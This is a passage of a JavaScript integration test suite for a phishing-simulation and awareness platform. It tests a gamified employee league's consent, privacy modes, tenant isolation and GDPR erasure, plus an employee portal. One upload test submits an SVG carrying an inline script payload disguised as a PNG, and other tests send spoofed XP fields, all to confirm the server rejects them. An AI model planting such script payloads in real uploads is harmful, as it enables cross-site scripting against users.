  assert(afterClickView.path === 'CLICKED' && typeof afterClickView.pathMessage.followUp === 'string', `a report after a click is acknowledged on the learning page, never turned into a detection (got ${afterClickView.path})`);
  const bystanderView = (await api(`/public/league/${bystanderToken}`)).body;
  assert(bystanderView.totalXp === lateReport.body.reward.totalXp && bystanderView.totalXp < 30, 'a spoofed employeeId/xp in the request body rewarded nobody else (the bystander only has their own half-value report)');

  // --- anti-spoofing on the league endpoints ---
  const badType = await api(`/public/league/${reporterToken}/activity`, { method: 'POST', body: JSON.stringify({ type: 'BADGE_UNLOCKED' }) });
  assert(badType.status === 400, 'a client cannot report a BADGE_UNLOCKED / XP event (400)');
  const extra = await api(`/public/league/${reporterToken}/activity`, { method: 'POST', body: JSON.stringify({ type: 'GAMIFICATION_VIEWED', xp: 500, employeeId: bystander.id }) });
  assert(extra.status === 400, 'xp / employeeId fields are rejected outright (forbidNonWhitelisted)');
  const okActivity = await api(`/public/league/${reporterToken}/activity`, { method: 'POST', body: JSON.stringify({ type: 'GAMIFICATION_VIEWED' }) });
  assert(okActivity.status === 204, 'a whitelisted usage event is accepted');
  const junk = await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ displayMode: 'EVIL', enabledAt: '1999-01-01T00:00:00.000Z', leaderboardIndividual: 'yes', hacked: true }) }, orgA.accessToken);
  assert(junk.body.displayMode === 'ANONYMOUS' && junk.body.leaderboardIndividual === false && !('hacked' in junk.body) && junk.body.enabledAt !== '1999-01-01T00:00:00.000Z', 'settings input is sanitised (unknown/mistyped values are dropped)');

  // --- challenges: start once, cannot be forced ---
  const start1 = await api(`/public/league/${reporterToken}/challenges/phishing-hunter/start`, { method: 'POST' });
  const start2 = await api(`/public/league/${reporterToken}/challenges/phishing-hunter/start`, { method: 'POST' });
  const startBad = await api(`/public/league/${reporterToken}/challenges/does-not-exist/start`, { method: 'POST' });
  const startWeekly = await api(`/public/league/${reporterToken}/challenges/vigilance-de-la-semaine/start`, { method: 'POST' });
  assert(start1.body.started === true && start2.body.started === false && startBad.body.started === false && startWeekly.body.started === false, 'a challenge starts once; unknown and automatic (weekly) ones cannot be started');

  // --- taking part is each person's choice: nobody is ranked before choosing to (F1) ---
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, displayMode: 'ANONYMOUS' }) }, orgA.accessToken);
  const notYet = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  const notYetHub = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  assert(notYet.rows.length === 0 && notYetHub.podium.rows.length === 0 && notYetHub.ranking.rows.length === 0 && notYetHub.participants === 0, `nobody who has not chosen to take part is ranked — not even for a manager (got ${notYet.rows.length} rows, ${notYetHub.podium.rows.length} on the podium)`);
  // Consent never goes through a simulation token (it can have been forwarded): only through the link sent to the person.
  assert((await api(`/public/league/${reporterToken}/participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) })).status === 404, 'a simulation token cannot change anyone\'s participation');
  const spaceOf = async (t) => (await api(`/public/league/${t}/portal-link`, { method: 'POST' })).body._devPath.replace('/mon-espace/', '');
  const reporterSpace = await spaceOf(reporterToken);
  const bystanderSpace = await spaceOf(bystanderToken);
  const joined = [await api(`/public/portal/${reporterSpace}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) }), await api(`/public/portal/${bystanderSpace}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) })];
  assert(joined.every((r) => r.status === 200 && r.body.optedIn === true), 'each person joins the rankings from their own space');
  assert((await api('/gamification/league/participation', { method: 'PUT', body: JSON.stringify({ optIn: true }) }, orgA.accessToken)).status === 404, 'a manager who is not an employee has no participation of their own to change');

  // --- individual ranking: privacy modes ---
  // The employee view is rate-limited to 30 reads a minute: wait for a fresh window before this block.
  await new Promise((resolve) => setTimeout(resolve, 61_000));
  const anon = (await api(`/public/league/${reporterToken}?period=all-time`)).body.leaderboard.individual;
  assert(anon.rows.length >= 1 && !JSON.stringify(anon).includes('League') && !/employeeId|ref"|email/i.test(JSON.stringify(anon)), 'anonymous mode: no name, id or e-mail on the employee-facing ranking');
  const mine = (await api(`/public/league/${reporterToken}?period=all-time`)).body.leaderboard.individual;
  assert(mine.me && mine.me.you === true && mine.rows.some((r) => r.you), 'the viewer\'s own "Vous" row is present');
  const others = (await api(`/public/league/${bystanderToken}?period=all-time`)).body.leaderboard.individual;
  assert(others.me && others.me.you === true && others.rows.filter((r) => r.you).length <= 1 && others.me.value === 15 && mine.me.value === 30, 'each person only ever sees THEIR OWN row flagged "Vous" (bystander 15 XP, reporter 30 XP)');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, displayMode: 'NAMES' }) }, orgA.accessToken);
  const named = (await api(`/public/league/${reporterToken}?period=all-time`)).body.leaderboard.individual;
  assert(named.rows.some((r) => /^Leaguer T\.$/.test(r.label)), `names mode shows "Prénom N." only on the employee view (got ${named.rows.map((r) => r.label).join(', ')})`);
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, displayMode: 'ANONYMOUS' }) }, orgA.accessToken);
  const anonAgain = (await api(`/public/league/${reporterToken}?period=all-time`)).body.leaderboard.individual;
  assert(!JSON.stringify(anonAgain).includes('League'), 'switching back to anonymous is immediate on the employee view (the cache is invalidated by the settings change)');

  // --- reconcile is idempotent ---
  const before = (await api(`/public/league/${reporterToken}`)).body.totalXp;
  await api('/gamification/reconcile', { method: 'POST' }, orgA.accessToken);
  await new Promise((resolve) => setTimeout(resolve, 3500));
  await api('/gamification/reconcile', { method: 'POST' }, orgA.accessToken);
  await new Promise((resolve) => setTimeout(resolve, 3500));
  assert((await api(`/public/league/${reporterToken}`)).body.totalXp === before, 'running the reconcile/backfill twice never adds XP');

  // --- tenant isolation (API + cache) ---
  const boardB = (await api('/gamification/leaderboard?period=all-time', {}, orgB.accessToken)).body;
  assert(boardB.rows.length === 0 && !JSON.stringify(boardB).includes('League'), 'organisation B sees none of organisation A\'s ranking (nor a cached copy of it)');
  const overviewB = (await api('/gamification/overview?period=all-time', {}, orgB.accessToken)).body;
  assert(overviewB.kpis.xp.total === 0 && overviewB.kpis.participation.participants === 0, 'organisation B\'s Cyber Culture overview counts none of A\'s XP');
  // With B's managers' named view ON, so the tenant check itself is what refuses (not the setting).
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ managerNames: true }) }, orgB.accessToken);
  const crossProgress = await api(`/gamification/employees/${reporter.id}/progress`, {}, orgB.accessToken);
  const crossBadges = (await api('/gamification/employees/badges', {}, orgB.accessToken)).body;
  assert(crossBadges.enabled === true && !(reporter.id in crossBadges.byEmployee), 'organisation B\'s Employees-list figures never include an organisation A employee');
  assert(!crossProgress.body || Object.keys(crossProgress.body).length === 0, 'organisation B cannot read the progression of an organisation A employee');
  const catalogB = (await api('/gamification/badges', {}, orgB.accessToken)).body;
  assert(catalogB.badges.every((b) => b.unlocked === false), 'organisation B has no unlocked badge from A');
  assert((await api('/gamification/overview')).status === 401 && (await api('/settings/gamification')).status === 401, 'the admin API requires authentication');
  const settingsB = (await api('/settings/gamification', {}, orgB.accessToken)).body;
  assert(settingsB.leaderboardIndividual === false, 'organisation A\'s settings changes did not leak into B');

  // --- monthly season: podium, position, privacy switches, tenant isolation ---
  const thisMonth = new Date().toISOString().slice(0, 7);
  const hubA = (await api('/gamification/league', {}, orgA.accessToken)).body;
  assert(hubA.enabled && hubA.hub.enabled && hubA.hub.season.key === thisMonth && hubA.hub.season.current === true && hubA.hub.season.closed === false, 'the hub opens on the current month, still open');
  assert(hubA.hub.settings.recognition === true && hubA.hub.podium.visible === true && hubA.hub.podium.rows.length >= 2, 'recognition (podium) is on by default and the two people who scored are ranked');
  assert(hubA.hub.podium.titleAwarded === false, 'the title is never awarded while the month is still open');
  await new Promise((resolve) => setTimeout(resolve, 61_000));
  const hubPublic = (await api(`/public/league/${reporterToken}`)).body;
  assert(!JSON.stringify(hubPublic.hub).includes('League') && !/employeeId|organizationId|"ref"|"email"|clicked|cliqu|risk|erreur/i.test(JSON.stringify(hubPublic.hub)), 'the employee-facing hub (anonymous mode) exposes no name, id, opaque ref, e-mail, click/error count or risk score');
  const repSeason = (await api(`/public/league/${reporterToken}`)).body;
  const byeSeason = (await api(`/public/league/${bystanderToken}`)).body;
  assert(repSeason.hub.me.score === 30 && byeSeason.hub.me.score === 15, `season points follow the rules (report 30, late report 15) — got ${repSeason.hub.me.score}/${byeSeason.hub.me.score}`);
  assert(repSeason.hub.me.rank < byeSeason.hub.me.rank, 'each person sees their own rank (30 points ranks above 15)');
  assert(byeSeason.hub.me.gapToNext && byeSeason.hub.me.gapToNext.points >= 1 && byeSeason.hub.me.gapToNext.points <= 16 && repSeason.hub.me.breakdown.base === 30 && repSeason.hub.me.breakdown.multiplier === 1, 'the gap to the person above is at least one point (never more than the 30 - 15 + 1 to the reporter), and a single action carries no bonus');
  // One score everywhere (F6): the employee page's list, the managers' leaderboard and the hub rank on the same season points.
  const hubRanking = (await api('/gamification/league', {}, orgA.accessToken)).body.hub.ranking.rows.map((r) => `${r.rank}:${r.score}`).join();
  const adminBoard = (await api('/gamification/leaderboard', {}, orgA.accessToken)).body.rows.map((r) => `${r.rank}:${r.value}`).join();
  assert(hubRanking.length > 0 && hubRanking === adminBoard && repSeason.leaderboard.individual.me.value === repSeason.hub.me.score && byeSeason.leaderboard.individual.me.value === byeSeason.hub.me.score, `every ranking uses the season points (hub ${hubRanking} / leaderboard ${adminBoard})`);
  assert(hubA.personal === null, 'a manager who is not an employee gets the season but no personal block');
  assert((await api(`/gamification/league?season=garbage`, {}, orgA.accessToken)).body.hub.season.key === thisMonth && (await api(`/gamification/league?season=2999-01`, {}, orgA.accessToken)).body.hub.season.key === thisMonth, 'an invalid or future season falls back to the current month');
  const oldSeason = (await api('/gamification/league?season=2020-01', {}, orgA.accessToken)).body.hub;
  assert(oldSeason.season.closed === true && oldSeason.season.daysLeft === 0 && oldSeason.podium.rows.length === 0 && oldSeason.podium.titleAwarded === false, 'an old month nobody played in is closed, empty, and awards nothing');

  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ recognition: false, leaderboardIndividual: true }) }, orgA.accessToken);
  const noRecognition = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  assert(noRecognition.podium.visible === false && noRecognition.podium.rows.length === 0 && noRecognition.rising === null && noRecognition.palmares.length === 0 && noRecognition.ranking.visible === true, 'switching recognition off hides the podium, the rising star and the palmarès immediately (cache invalidated)');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ recognition: true, leaderboardIndividual: false }) }, orgA.accessToken);
  const podiumOnly = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  assert(podiumOnly.podium.visible === true && podiumOnly.ranking.visible === false && podiumOnly.ranking.rows.length === 0, 'podium only: the full individual list stays hidden');
  const podiumOnlyMe = (await api(`/public/league/${bystanderToken}`)).body.hub;
  assert(podiumOnlyMe.me.rank >= 1 && (podiumOnlyMe.me.gapToNext === null || podiumOnlyMe.me.gapToNext.label === null || podiumOnly.podium.rows.some((r) => r.label === podiumOnlyMe.me.gapToNext.label)), 'without a full list, the person above is only named when they are already on the podium');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboard: false }) }, orgA.accessToken);
  const noBoards = (await api(`/public/league/${bystanderToken}`)).body.hub;
  assert(noBoards.podium.visible === false && noBoards.ranking.visible === false && noBoards.me.rank === null && noBoards.me.score === 15 && noBoards.collective === null, 'with rankings off, nobody sees a rank — only their own points');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboard: true, leaderboardIndividual: true, displayMode: 'ANONYMOUS' }) }, orgA.accessToken);

  // --- the managers' named view: off unless the organisation switches it on, and then announced to employees (F2) ---
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: false, displayMode: 'ANONYMOUS', managerNames: false }) }, orgA.accessToken);
  const mgrOff = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  const boardOff = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  assert(mgrOff.settings.managerNames === false && mgrOff.ranking.visible === false && !JSON.stringify(mgrOff).includes('Leaguer') && boardOff.disabled === 'INDIVIDUAL_OFF', 'by default a manager sees the league exactly as employees do: podium under aliases, no list, no name — and both admin endpoints agree');
  const perPersonOff = [(await api('/gamification/employees/badges', {}, orgA.accessToken)).body, (await api(`/gamification/employees/${reporter.id}/progress`, {}, orgA.accessToken)).body];
  assert(perPersonOff.every((b) => b.enabled === false) && Object.keys(perPersonOff[0].byEmployee).length === 0, 'and no per-person level, XP, badge or title (Employees list, profile)');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ managerNames: true }) }, orgA.accessToken);
  const mgrOn = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  const boardOn = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  assert(mgrOn.settings.managerNames === true && mgrOn.ranking.visible === true && mgrOn.ranking.rows.some((r) => /^Leaguer T\.$/.test(r.label)) && boardOn.disabled === null && boardOn.rows.some((r) => /^Leaguer T\.$/.test(r.label)), 'switched on: a manager sees the participants by name, in the hub and the leaderboard alike');
  assert((await api('/gamification/employees/badges', {}, orgA.accessToken)).body.enabled === true, 'and the per-person figures of the Employees list');
  const told = (await api(`/public/league/${bystanderToken}`)).body.hub;
  assert(told.settings.managerNames === true && told.ranking.visible === false && !JSON.stringify(told).includes('Leaguer'), 'employees are told managers see names — while their own view stays as configured (aliases, no list)');
  // Alternating names (manager) / aliases (employee page) keeps each mode's own cached view — neither overwrites nor leaks into the other (F14).
  const mgrAgain = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  const toldAgain = (await api(`/public/league/${bystanderToken}`)).body.hub;
  assert(mgrAgain.settings.displayMode === 'NAMES' && mgrAgain.ranking.rows.some((r) => /^Leaguer T\.$/.test(r.label)) && toldAgain.settings.displayMode === 'ANONYMOUS' && !JSON.stringify(toldAgain).includes('Leaguer'), 'alternating manager (names) and employee (aliases) reads: each mode keeps its own labels');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, managerNames: true }) }, orgA.accessToken);

  // --- a manager limited to some groups sees the League of those groups only (F3) ---
  const { body: scopeGroup } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `League scope ${stamp}`, employeeIds: [bystander.id] }) }, orgA.accessToken);
  const { body: scopeRole } = await api('/custom-roles', { method: 'POST', body: JSON.stringify({ name: `League scoped ${stamp}`, permissions: ['gamification.view', 'employees.view'] }) }, orgA.accessToken);
  const scopedEmail = `league-scoped-${stamp}@example.com`;
  await createMember({ firstName: 'Scoped', lastName: 'Manager', email: scopedEmail, password: 'Password123!', role: 'ANALYST', customRoleId: scopeRole.id, scopedGroupIds: [scopeGroup.id] }, orgA.accessToken);
  const scoped = await login(scopedEmail, 'Password123!');
  const ownerLeague = (await api('/gamification/league', {}, orgA.accessToken)).body;
  const scopedLeague = (await api('/gamification/league', {}, scoped.accessToken)).body;
  assert(ownerLeague.hub.ranking.rows.length === 2 && scopedLeague.hub.ranking.rows.length === 1 && scopedLeague.hub.ranking.rows[0].label === 'Leagueb T.' && !JSON.stringify(scopedLeague).includes('Leaguer'), `a manager limited to one group sees only that group's people in the League (got ${scopedLeague.hub.ranking.rows.map((r) => r.label).join(', ')})`);
  assert(scopedLeague.restrictedToGroups?.length === 1 && scopedLeague.hub.podium.rows.length === 1 && scopedLeague.hub.podium.outsideScope.length === 1, 'the hub says it is limited, and a podium place held outside the group is reported as such (not as free)');
  const scopedBoard = (await api('/gamification/leaderboard?period=all-time', {}, scoped.accessToken)).body;
  const scopedPerPerson = (await api('/gamification/employees/badges', {}, scoped.accessToken)).body;
  assert(scopedBoard.rows.length === 1 && scopedBoard.total === 1 && !(reporter.id in scopedPerPerson.byEmployee), 'same on the leaderboard and the Employees-list figures');
  const outOfScope = await api(`/gamification/employees/${reporter.id}/progress`, {}, scoped.accessToken);
  assert(outOfScope.status === 200 && !outOfScope.body, 'a person outside the group: exactly like an unknown person');
  assert((await api('/gamification/overview?period=all-time', {}, scoped.accessToken)).body.kpis.participation.population === 1, 'the engagement figures cover the group only');

  const hubB = (await api('/gamification/league', {}, orgB.accessToken)).body.hub;
  assert(hubB.participants === 0 && hubB.podium.rows.length === 0 && hubB.palmares.length === 0 && !JSON.stringify(hubB).includes('League'), 'organisation B sees nothing of organisation A\'s season (podium, ranking, cache)');
  assert((await api('/gamification/league')).status === 401, 'the hub requires authentication');
  const prevMonth = new Date(Date.UTC(new Date().getUTCFullYear(), new Date().getUTCMonth() - 1, 1)).toISOString().slice(0, 7);
  const closedTwice = [(await api(`/gamification/league?season=${prevMonth}`, {}, orgA.accessToken)).status, (await api(`/gamification/league?season=${prevMonth}`, {}, orgA.accessToken)).status];
  assert(closedTwice.every((code) => code === 200), 'closing a finished month is idempotent (asking twice is fine)');
  // --- leaving: off the podium and every ranking at once, own points kept ---
  const podiumIn = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  await api(`/public/portal/${bystanderSpace}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: false }) });
  const podiumOut = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  const boardOut = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  assert(podiumOut.participants === podiumIn.participants - 1 && podiumOut.podium.rows.length === podiumIn.podium.rows.length - 1 && boardOut.rows.length === podiumIn.participants - 1, `leaving the league removes the person from the podium and every ranking at once, cache included (${podiumIn.participants} → ${podiumOut.participants})`);
  const leftView = (await api(`/public/league/${bystanderToken}`)).body.hub;
  assert(leftView.participation?.optedIn === false && leftView.me.score === 15 && leftView.me.rank === null && leftView.me.gapToNext === null, 'a person who left still sees their own points, but no rank');
  await api(`/public/portal/${bystanderSpace}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) });
  const consent = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  assert(consent.participants === podiumIn.participants, 'joining again puts them back');
  // --- an inactive person leaves every ranking at once, and their League link closes; reactivating restores everything (F4) ---
  await api(`/employees/${bystander.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'INACTIVE' }) }, orgA.accessToken);
  const inactiveHub = (await api('/gamification/league', {}, orgA.accessToken)).body.hub;
  const inactiveLink = await api(`/public/league/${bystanderToken}`);
  assert(inactiveHub.participants === consent.participants - 1 && inactiveLink.status === 410, `an inactive employee is ranked nowhere (cache included) and their League link answers 410 (${consent.participants} → ${inactiveHub.participants}, link ${inactiveLink.status})`);
  await api(`/employees/${bystander.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'ACTIVE' }) }, orgA.accessToken);
  assert((await api('/gamification/league', {}, orgA.accessToken)).body.hub.participants === consent.participants && (await api(`/public/league/${bystanderToken}`)).status === 200, 'reactivated: back in the rankings, link working again');
  const participantsBefore = consent.participants;

  // --- RGPD erasure ---
  const { body: adminView } = await api(`/gamification/employees/${reporter.id}/progress`, {}, orgA.accessToken);
  assert(adminView.enabled && adminView.totalXp === before && !/click|cliqu|risk|erreur/i.test(JSON.stringify(adminView)), 'the admin sees the person\'s progression (XP, badges) and nothing negative');
  await api(`/employees/${reporter.id}/erase`, { method: 'POST' }, orgA.accessToken);
  assert((await api(`/public/league/${reporterToken}`)).status === 410, 'after erasure the personal link no longer works');
  const afterErase = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  assert(!afterErase.rows.some((r) => r.value === before && before > 0 && r.you), 'an erased person no longer appears in the ranking');
  assert((await api(`/gamification/employees/${reporter.id}/progress`, {}, orgA.accessToken)).status !== 500, 'erased employee lookups do not crash');
  const participantsAfter = (await api('/gamification/league', {}, orgA.accessToken)).body.hub.participants;
  assert(participantsAfter === participantsBefore - 1, `an erased person leaves the season at once, cache included (${participantsBefore} → ${participantsAfter})`);
}

async function testEmployeePortal(orgA, orgB) {
  console.log('\nEmployee portal ("Mon espace"): aggregation, token rotation, cross-surface linking, tenant isolation');
  const stamp = Date.now();

  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `portal-${stamp}@example.com`, firstName: 'Portal', lastName: 'Test' }) }, orgA.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Portal ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0].id, employeeIds: [employee.id] }) }, orgA.accessToken);
  const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const { body: roster } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgA.accessToken);
  const recipientId = roster.items.find((r) => r.employeeId === employee.id)?.recipientId;
  const leagueToken = launch._devTrackingUrls.find((u) => u.recipientId === recipientId).trackingUrl.split('/t/')[1];

  const { body: training } = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Portal course ${stamp}` }) }, orgA.accessToken);
  await api(`/trainings/${training.id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's1', title: 'S', items: [{ id: 'k1', type: 'KEY_POINT', title: 'K', body: 'B' }] }] } }) }, orgA.accessToken);
  await api(`/trainings/${training.id}/publish`, { method: 'POST' }, orgA.accessToken);
  const { body: assigned } = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId: training.id, employeeIds: [employee.id], sendEmail: false }) }, orgA.accessToken);
  const assignmentId = assigned.created[0].assignmentId;
  // Waits until the person's report shows in their season points (read through their own League page).
  const waitForPortalScore = async () => {
    for (let i = 0; i < 20; i += 1) {
      const view = (await api(`/public/league/${leagueToken}`)).body;
      if (view?.hub?.me?.score > 0) return view;
      await new Promise((resolve) => setTimeout(resolve, 500));
    }
    return null;
  };

  // --- a simulation's token can have been forwarded: it never opens the space, the link goes to the person's own address ---
  assert((await api('/public/portal/not-a-real-token')).status === 410, 'an unknown portal token is refused (410)');
  const fromLeague = await api(`/public/league/${leagueToken}/portal-link`, { method: 'POST' });
  assert(fromLeague.status === 200 && fromLeague.body.sent === true && fromLeague.body.path === undefined, 'the League page sends the "Mon espace" link by e-mail and never hands it to whoever clicked');
  const portalToken = fromLeague.body._devPath.replace('/mon-espace/', '');

  // --- profile: photo (real image bytes only, size-capped, removable) and the reminder preference ---
  const pngBytes = Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d4944415478da6364f8cff01f0004060200a43e5f440000000049454e44ae426082', 'hex');
  const uploadPhoto = async (bytes, mime, name) => {
    const form = new FormData();
    form.append('file', new Blob([bytes], { type: mime }), name);
    const res = await fetch(`${API_URL}/public/portal/${portalToken}/profile/avatar`, { method: 'POST', body: form });
    return { status: res.status, body: await res.json().catch(() => null) };
  };
  const photo = await uploadPhoto(pngBytes, 'image/png', 'me.png');
  assert(photo.status === 200 && photo.body.avatarUrl?.startsWith('/uploads/avatars/'), 'an employee can add a real PNG as profile photo');
  const { body: staffList } = await api('/employees', {}, orgA.accessToken);
  const listed = (staffList.items ?? staffList.data ?? []).find((e) => e.id === employee.id);
  assert(listed && listed.avatarUrl === photo.body.avatarUrl, 'the photo is visible to the organization in the admin employee list');
  const fake = await uploadPhoto(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), 'image/png', 'evil.png');
  assert(fake.status === 400, 'a file that is not a real image (SVG with a script, renamed) is refused');
  const { body: withPhoto } = await api(`/public/portal/${portalToken}`);
  assert(withPhoto.profile.avatarUrl === photo.body.avatarUrl && withPhoto.profile.remindersEnabled === true, 'the dashboard shows the photo and reminders on by default');
  const removed = await api(`/public/portal/${portalToken}/profile/avatar`, { method: 'DELETE' });
  assert(removed.status === 200 && removed.body.avatarUrl === null, 'the photo can be removed');
  const offReminders = await api(`/public/portal/${portalToken}/profile/reminders`, { method: 'PUT', body: JSON.stringify({ enabled: false }) });
  assert(offReminders.status === 200 && offReminders.body.remindersEnabled === false, 'an employee can opt out of reminder e-mails');
  const badReminders = await api(`/public/portal/${portalToken}/profile/reminders`, { method: 'PUT', body: JSON.stringify({ enabled: 'yes' }) });
  assert(badReminders.status === 400, 'the reminder switch accepts only a clean boolean');
  await api(`/public/portal/${portalToken}/profile/reminders`, { method: 'PUT', body: JSON.stringify({ enabled: true }) });

  // --- Cyber League participation: the employee's own choice, and the board lists participants only ---
  const notTaking = await api(`/public/portal/${portalToken}`);
  assert(notTaking.body.league === null || notTaking.body.league.optedIn === false, 'nobody is on the participants-only board by default');
  const takeOff = await api(`/public/portal/${portalToken}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) });
  assert(takeOff.status === 200 && takeOff.body.optedIn === true, 'an employee can choose to take part in the Cyber League');
  const junkOptIn = await api(`/public/portal/${portalToken}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: 'yes', organizationId: 'x' }) });
  assert(junkOptIn.status === 400, 'the participation switch refuses anything but a clean boolean');
  const unknownLeague = await api('/public/portal/not-a-real-token/league-participation', { method: 'PUT', body: JSON.stringify({ optIn: true }) });
  assert(unknownLeague.status === 410, 'an unknown token cannot change anyone\'s participation');
  await api(`/public/portal/${portalToken}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: false }) });

  // --- the "Mon espace" board: the season ranking itself (F6), people who take part only (F1), and names for managers only
  //     when the organisation switched it on (F2) — the employee's own board never shows names in anonymous mode ---
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, displayMode: 'ANONYMOUS', managerNames: false }) }, orgA.accessToken);
  const mgrBoardOff = (await api('/gamification/leaderboard', {}, orgA.accessToken)).body;
  assert(mgrBoardOff.mode === 'ANONYMOUS' && !mgrBoardOff.rows.some((r) => /^Portal/.test(r.label)), 'by default a manager\'s board uses the employees\' display mode (no names)');
  await api(`/public/simulation/${leagueToken}/report`, { method: 'POST' });
  assert(await waitForPortalScore(), 'the report is credited in the person\'s season points');
  const outBoard = (await api(`/public/portal/${portalToken}`)).body.league;
  assert(outBoard && outBoard.optedIn === false && outBoard.board === null, 'not taking part: "Mon espace" offers the choice and shows no board');
  await api(`/public/portal/${portalToken}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: true }) });
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ leaderboardIndividual: true, displayMode: 'ANONYMOUS', managerNames: true }) }, orgA.accessToken);
  const portalLeague = (await api(`/public/portal/${portalToken}`)).body.league;
  const ownLeague = (await api(`/public/league/${leagueToken}`)).body;
  assert(portalLeague.optedIn === true && portalLeague.managerNames === true && portalLeague.board && portalLeague.board.me?.you === true, 'taking part: the board shows the person\'s own row, and says managers see names');
  assert(portalLeague.board.me.value === ownLeague.hub.me.score && portalLeague.board.me.rank === ownLeague.hub.me.rank && portalLeague.board.me.value > 0, `the "Mon espace" board is the season ranking itself — same points and rank as the League page (${portalLeague.board.me.value} pts, rank ${portalLeague.board.me.rank})`);
  assert(portalLeague.board.mode === 'ANONYMOUS' && !JSON.stringify(portalLeague.board).match(/Portal|League[rb]? T\./), 'the employee\'s own board stays anonymous even when managers see names');
  const mgrBoardOn = (await api('/gamification/leaderboard', {}, orgA.accessToken)).body;
  assert(mgrBoardOn.mode === 'NAMES' && mgrBoardOn.rows.some((r) => r.label === 'Portal T.'), 'with the managers\' named view on, a manager sees the participant by name');
  await api(`/public/portal/${portalToken}/league-participation`, { method: 'PUT', body: JSON.stringify({ optIn: false }) });
  const mgrBoardLeft = (await api('/gamification/leaderboard', {}, orgA.accessToken)).body;
  const leftLeague = (await api(`/public/portal/${portalToken}`)).body.league;
  assert(!mgrBoardLeft.rows.some((r) => r.label === 'Portal T.') && leftLeague.optedIn === false && leftLeague.board === null, 'after leaving from "Mon espace": gone from every board at once');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({}) }, orgA.accessToken);

  // --- the aggregator: real data from training + gamification + risk, nothing invented ---
  const dash = (await api(`/public/portal/${portalToken}`)).body;
  assert(Array.isArray(dash.trainings.overdue) && dash.trainings.overdue.length === 0, 'the dashboard lists overdue courses separately (none yet)');
  assert(dash.trainings.toDo.some((t) => t.id === assignmentId), 'the dashboard lists the real assigned training as "to do"');
  assert(dash.trainings.done.length === 0, 'nothing completed yet');
  assert(typeof dash.nextBestAction?.title === 'string' && dash.nextBestAction.kind, 'a next-best-action is always present, with a source (RISK/GAMIFICATION/NONE)');
  assert(dash.progression?.level?.name === 'Initié', 'progression reuses the real gamification profile (starts at level Initié)');
  // Training `score` here is the employee's OWN quiz result (fine to show) — not the Human Risk score, which this
  // response never includes a field for at all (only `health.stage/label/text/step`, the already-softened rewrite).
  assert(!/employeeId|organizationId|"email"/i.test(JSON.stringify(dash)), 'the dashboard never leaks an id or an e-mail');

  // --- links survive use: a new one never cuts the previous one ---
  const fromLearning = await api(`/public/learning/${leagueToken}/portal-link`, { method: 'POST' });
  assert(fromLearning.status === 200 && fromLearning.body.sent === true && fromLearning.body.path === undefined, 'the post-simulation page sends the link by e-mail too, and gives nothing to whoever clicked');
  const portalToken2 = fromLearning.body._devPath.replace('/mon-espace/', '');
  assert(portalToken2 !== portalToken, 'each link is a new one');
  assert((await api(`/public/portal/${portalToken}`)).status === 200 && (await api(`/public/portal/${portalToken2}`)).status === 200, 'both links work at the same time');

  // --- starting an assigned training from the portal mints a real, working course link, and the e-mail's own link keeps working ---
  const emailCourse = await api(`/training-assignments/${assignmentId}/link`, { method: 'POST' }, orgA.accessToken);
  const emailCourseToken = emailCourse.body.path?.replace('/cours/', '');
